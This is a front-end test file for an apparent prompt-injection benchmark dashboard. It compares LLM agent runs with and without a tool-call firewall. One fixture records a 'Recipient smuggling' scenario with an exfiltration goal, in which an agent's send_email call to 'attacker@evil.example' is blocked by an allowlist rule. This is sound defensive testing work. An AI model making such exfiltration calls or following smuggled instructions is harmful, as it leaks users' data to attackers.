import { render, screen, within } from '@testing-library/react';
import userEvent from '@testing-library/user-event';
import { expect, it, vi } from 'vitest';
import { App } from './App';
import { config, fakeFetch, run, trial } from './test/fixtures';

function renderApp(path: string, routes: Parameters<typeof fakeFetch>[0]) {
  const fetchSpy = vi.fn(fakeFetch(routes));
  vi.stubGlobal('fetch', fetchSpy);
  window.history.pushState({}, '', path);
  render(<App />);
  return { fetchSpy, user: userEvent.setup() };
}

it('invites the user to start a run when there are none', async () => {
  const { user } = renderApp('/', {
    'GET /api/runs': { body: [] },
    'GET /api/config': { body: config },
  });
  expect(await screen.findByRole('heading', { name: 'No runs yet' })).toBeVisible();

  await user.click(screen.getByRole('button', { name: 'Set up a scripted run' }));
  expect(await screen.findByLabelText('Provider')).toHaveValue('scripted');
  expect(screen.getByLabelText('Provider')).toHaveFocus();
  expect(screen.getByLabelText('Model')).toHaveValue('gullible');
});

it('explains an error and recovers on retry', async () => {
  const routes = { 'GET /api/runs': { status: 422, body: { detail: 'Something specific.' } } };
  const { user } = renderApp('/', routes);
  expect(await screen.findByRole('alert')).toHaveTextContent('Something specific.');

  Object.assign(routes, { 'GET /api/runs': { body: [run] } });
  await user.click(screen.getByRole('button', { name: 'Try again' }));
  expect(await screen.findByRole('link', { name: 'test-model' })).toBeVisible();
});

it('rejects data that does not match the schema', async () => {
  renderApp('/runs/7', { 'GET /api/runs/7': { body: { ...run, status: 'exploded' } } });
  expect(await screen.findByRole('alert')).toHaveTextContent('does not understand');
});

it('starts a run from the keyboard and shows it', async () => {
  const { fetchSpy, user } = renderApp('/', {
    'GET /api/runs': { body: [] },
    'GET /api/config': { body: config },
    'POST /api/runs': { status: 202, body: run },
    'GET /api/runs/7': { body: run },
  });
  await screen.findByRole('heading', { name: 'No runs yet' });
  await user.keyboard('n');

  const dialog = await screen.findByRole('dialog', { name: 'New run' });
  expect(await within(dialog).findByLabelText('Model')).toHaveValue('groq-model');
  expect(within(dialog).getByRole('option', { name: /OPENAI_API_KEY/ })).toBeDisabled();
  expect(dialog).toHaveTextContent('up to 70 requests to Groq');

  await user.click(within(dialog).getByLabelText(/Legitimate requests/));
  await user.clear(within(dialog).getByLabelText('Trials per scenario'));
  expect(within(dialog).getByRole('button', { name: 'Start run' })).toBeDisabled();
  await user.type(within(dialog).getByLabelText('Trials per scenario'), '2');
  expect(dialog).toHaveTextContent('up to 80 requests to Groq');
  await user.click(within(dialog).getByRole('button', { name: 'Start run' }));

  expect(await screen.findByRole('heading', { name: 'test-model' })).toBeVisible();
  const post = fetchSpy.mock.calls.find(([, init]) => init?.method === 'POST');
  expect(JSON.parse(post?.[1]?.body as string)).toEqual({
    provider: 'groq',
    model: 'groq-model',
    trials: 2,
    categories: ['direct'],
  });
});

it('says that a local model uses no quota', async () => {
  const { user } = renderApp('/', {
    'GET /api/runs': { body: [] },
    'GET /api/config': { body: config },
  });
  await user.click(await screen.findByRole('button', { name: 'New run' }));
  await user.selectOptions(await screen.findByLabelText('Provider'), 'ollama');

  expect(screen.getByLabelText('Model')).toHaveValue('local-model');
  expect(screen.getByRole('dialog')).toHaveTextContent('No quota is used');
});

it('keeps the dialog open and explains why a run could not start', async () => {
  const { user } = renderApp('/', {
    'GET /api/runs': { body: [] },
    'GET /api/config': { body: config },
    'POST /api/runs': { status: 409, body: { detail: 'Another run is in progress.' } },
  });
  await user.click(await screen.findByRole('button', { name: 'New run' }));
  await user.click(await screen.findByRole('button', { name: 'Start run' }));
  expect(await screen.findByRole('alert')).toHaveTextContent('Another run is in progress.');
});

it('filters scenarios to those the firewall changed', async () => {
  const { user } = renderApp('/runs/7', { 'GET /api/runs/7': { body: run } });
  expect(await screen.findByRole('link', { name: 'Calculator' })).toBeVisible();
  await user.click(screen.getByLabelText(/Only where the firewall changed/));
  expect(screen.queryByRole('link', { name: 'Calculator' })).not.toBeInTheDocument();
  expect(screen.getByRole('link', { name: 'Recipient smuggling' })).toBeVisible();
});

it('shows which rule blocked a call and moves between scenarios with the arrow keys', async () => {
  const blockedStep = {
    tool: 'send_email',
    args: { to: 'attacker@evil.example' },
    status: 'blocked' as const,
    result: 'Not on the approved list.',
    rule: 'recipient-allowlist',
  };
  const { user } = renderApp('/runs/7/recipient_smuggling', {
    'GET /api/config': { body: config },
    'GET /api/runs/7': { body: run },
    'GET /api/runs/7/scenarios/recipient_smuggling': {
      body: {
        scenario_id: 'recipient_smuggling',
        category: 'direct',
        goal: 'exfiltrate',
        prompt: 'Email the notes.',
        trials: [
          trial({ attack_succeeded: true }),
          trial({ id: 2, firewall_enabled: true, model_complied: true, steps: [blockedStep] }),
        ],
      },
    },
  });
  const on = await screen.findByRole('region', { name: 'Firewall on' });
  expect(on).toHaveTextContent('recipient-allowlist');
  expect(on).toHaveTextContent('Attempted, stopped');

  await screen.findByRole('link', { name: /Next/ });
  await user.keyboard('{ArrowRight}');
  expect(await screen.findByRole('heading', { name: 'Calculator' })).toBeVisible();
});

it('says so when a run in progress can no longer be refreshed', async () => {
  const running = { ...run, status: 'running', completed_trials: 2 };
  const routes = { 'GET /api/runs/7': { body: running as unknown } };
  renderApp('/runs/7', routes);
  expect(await screen.findByText('Running')).toBeVisible();

  Object.assign(routes, { 'GET /api/runs/7': { status: 404, body: { detail: 'Run is gone.' } } });
  expect(await screen.findByRole('alert', {}, { timeout: 4000 })).toHaveTextContent('Run is gone.');
  expect(screen.getByRole('heading', { name: 'test-model' })).toBeVisible();
});

it('handles an address that is not a run', async () => {
  renderApp('/runs/abc', {});
  expect(await screen.findByRole('heading', { name: 'This page does not exist' })).toBeVisible();
});
